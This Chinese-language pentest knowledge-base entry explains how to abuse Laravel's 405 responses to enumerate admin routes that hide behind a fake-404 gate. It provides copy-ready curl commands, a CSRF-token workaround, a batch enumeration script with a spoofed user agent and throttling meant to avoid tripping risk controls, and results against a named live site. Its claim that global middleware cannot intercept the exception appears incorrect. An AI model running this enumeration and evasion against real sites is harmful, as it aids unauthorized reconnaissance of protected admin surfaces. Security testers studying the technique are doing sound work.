# Laravel 405 方法不匹配 = 路由存在性 oracle（绕过伪装404门禁）

## 1. 原理

Laravel 的路由匹配在 `Router::findRoute()` 阶段完成，两种异常严格分离：

| 情况 | 异常 | 响应 |
| --- | --- | --- |
| URI 不在路由表 | `NotFoundHttpException` | 404 `{"message":"The route <uri> could not be found."}` |
| URI 在路由表、方法不在 allowed | `MethodNotAllowedHttpException` | **405** `{"message":"The <METHOD> method is not supported for route <uri>. Supported methods: <列表>."}` + `Allow` 头 |
| URI 与方法都匹配 | 进入中间件/控制器 | 业务响应（本例被自定义门禁改写为 21B 假404 `{"message":""}`） |

关键点：**方法不匹配在路由匹配阶段就抛异常，早于路由中间件与控制器**。目标把「未授权访问后台」统一伪装成 404 的门禁（middleware / controller guard）只能拦到第三行这条路径，第二行直接由异常处理器输出**真实 405 + 允许方法列表**。

因此：零凭证发一个「大概率不在 allow 列表」的方法（POST），即可把「已注册路由」与「不存在路由」区分开，并读出每条路由的允许方法。

## 2. 前置条件

- 目标为 Laravel（405 文案形如 `The POST method is not supported for route X. Supported methods: GET, HEAD.` 即为特征；Symfony 原生文案是 `No route found for "POST /x": Method Not Allowed (Allow: GET)`，注意区分）。
- 需要一个能过反爬/风控的会话（有的 CDN 会先下发 JS challenge）。一旦拿到会话，Laravel 会 `Set-Cookie: XSRF-TOKEN=...`。
- **CSRF 必须处理**：非 GET 请求要带 `X-XSRF-TOKEN`（cookie 值 **URL 解码后**），否则拿到 419，会被误判成「路由不存在」。参见同靶标条目 `laravel-csrf-正确姿势-xsrf-token-cookie-必须-url-解码后作-x-xsrf-token`。

## 3. 四步验证（可直接抄）

```bash
BASE=https://TARGET
J=$(mktemp)
curl -sk -c $J -b $J "$BASE/en" -o /dev/null
TOK=$(python3 -c "import urllib.parse,re;print(urllib.parse.unquote(re.search(r'XSRF-TOKEN\s+(\S+)',open('$J').read()).group(1)))")

# ① 基线：确认路由存在且允许 GET/HEAD
curl -sk -b $J -X OPTIONS "$BASE/admin/dashboard" -D- -o /dev/null
# → HTTP/2 200 ; allow: GET, HEAD ; content-length: 0

# ② 方法不匹配 → 真实 405 泄露 allow（绕过伪装404门禁）
curl -sk -b $J \
  -H "X-XSRF-TOKEN: $TOK" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Accept: application/json' \
  -H 'Content-Type: application/json' \
  -d '{}' "$BASE/admin/dashboard"
# → HTTP/2 405
# → {"message":"The POST method is not supported for route admin/dashboard. Supported methods: GET, HEAD."}

# ③ 阴性对照：不存在的路径 → 404 且文案不同
curl -sk -b $J -H "X-XSRF-TOKEN: $TOK" -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Accept: application/json' -H 'Content-Type: application/json' \
  -d '{}' "$BASE/admin/zzq-nonexist-7f3a1"
# → HTTP/2 404
# → {"message":"The route admin/zzq-nonexist-7f3a1 could not be found."}

# ④ 门禁对照：方法匹配的后台路由 → 假404（证明门禁只在方法匹配后生效）
curl -sk -b $J -H "X-XSRF-TOKEN: $TOK" -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Accept: application/json' -H 'Content-Type: application/json' \
  -d '{}' "$BASE/admin/login"
# → HTTP/2 404 ; {"message":""}   (21 字节)
```

### 判定表

| status | body 特征 | 结论 |
| --- | --- | --- |
| 405 | `Supported methods: ...` | **路由存在**，allow 列表可直接抄 |
| 404 | `The route X could not be found.` | 路由不存在 |
| 404 | `{"message":""}`（极短） | 路由存在，被伪装404门禁接住 |
| 419 | CSRF 相关文案 | token 缺失/未解码，**不能判为不存在** |
| 302 | 跳登录 | 路由存在 |
| 403/503 + HTML 挑战页 | 反爬/WAF | 换出口后再试，结论作废 |

## 4. 批量枚举脚本骨架

```python
import json, time, urllib.parse, requests

BASE = "https://TARGET"
s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                               "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"})
s.get(f"{BASE}/en", timeout=15)
tok = urllib.parse.unquote(s.cookies.get("XSRF-TOKEN") or "")
h = {"X-XSRF-TOKEN": tok, "X-Requested-With": "XMLHttpRequest",
     "Accept": "application/json", "Content-Type": "application/json"}

for path in open("admin_paths.txt"):          # 自定义字典：常见后台模块名
    p = "/admin/" + path.strip().lstrip("/")
    try:
        r = s.post(BASE + p, data="{}", headers=h, timeout=15, allow_redirects=False)
    except Exception as e:
        print("ERR", p, e); continue
    body = r.text[:200]
    if r.status_code == 405:
        allow = body.split("Supported methods:")[-1].strip(' "}.')
        print("HIT", p, allow)
    elif r.status_code == 404 and "could not be found" not in body:
        print("GATED", p, len(r.content))      # 存在但被门禁
    time.sleep(1.0)                            # 别把风控打醒
```

## 5. 本靶标实测结果（assetara.ai）

- 126 条 `/admin/*` 候选路径做 POST 分类，70 条做 GET 复核。
- 命中一批 405，读到的 allow 组合包括 `GET, HEAD` 与 `GET, HEAD, PUT, PATCH` 等，其中 **6 条仅/额外接受 PUT/PATCH 的写接口**（后台攻击面清单，未实际发写请求）。
- 所有**方法匹配**的后台路由一律返回 21 字节假404，包括 `/admin/login`。
- 结论：这是**信息泄露级**发现（后台路由表 + 允许方法），**不构成未授权数据读取或写入**，C 判据未达成。

## 6. 边界与失败原因

- **只泄露存在性与方法**，不要据此宣称「后台可访问」或「有越权」。真正拿数据要另外找方法匹配路径上的鉴权缺陷。
- **不要真发 PUT/PATCH/POST 到写接口**：一旦方法匹配就会真的进控制器，可能产生副作用（改单、提币、删数据）。
- 419 → token 没带或没 URL 解码。
- 全站任何路径都 405 → 前置代理/catch-all，先做阴性对照再下结论。
- 用 `OPTIONS` 做存在性判据不可靠：CORS 可能对**不存在**的路径也回 200/204（见知识库 `路由与端点发现的四个高频误判`）；本靶标 OPTIONS 恰好可信，但必须用阴性对照证实后才能用。
- 伪装404 有多种实现：路由中间件、控制器内 `abort(404)`、全局中间件。前两种会被 405 绕过，**全局中间件（global middleware）理论上也拦不到**，因为 MethodNotAllowedHttpException 在中间件管道之前抛出 —— 若实测命中门禁，说明门禁挂在路由级。
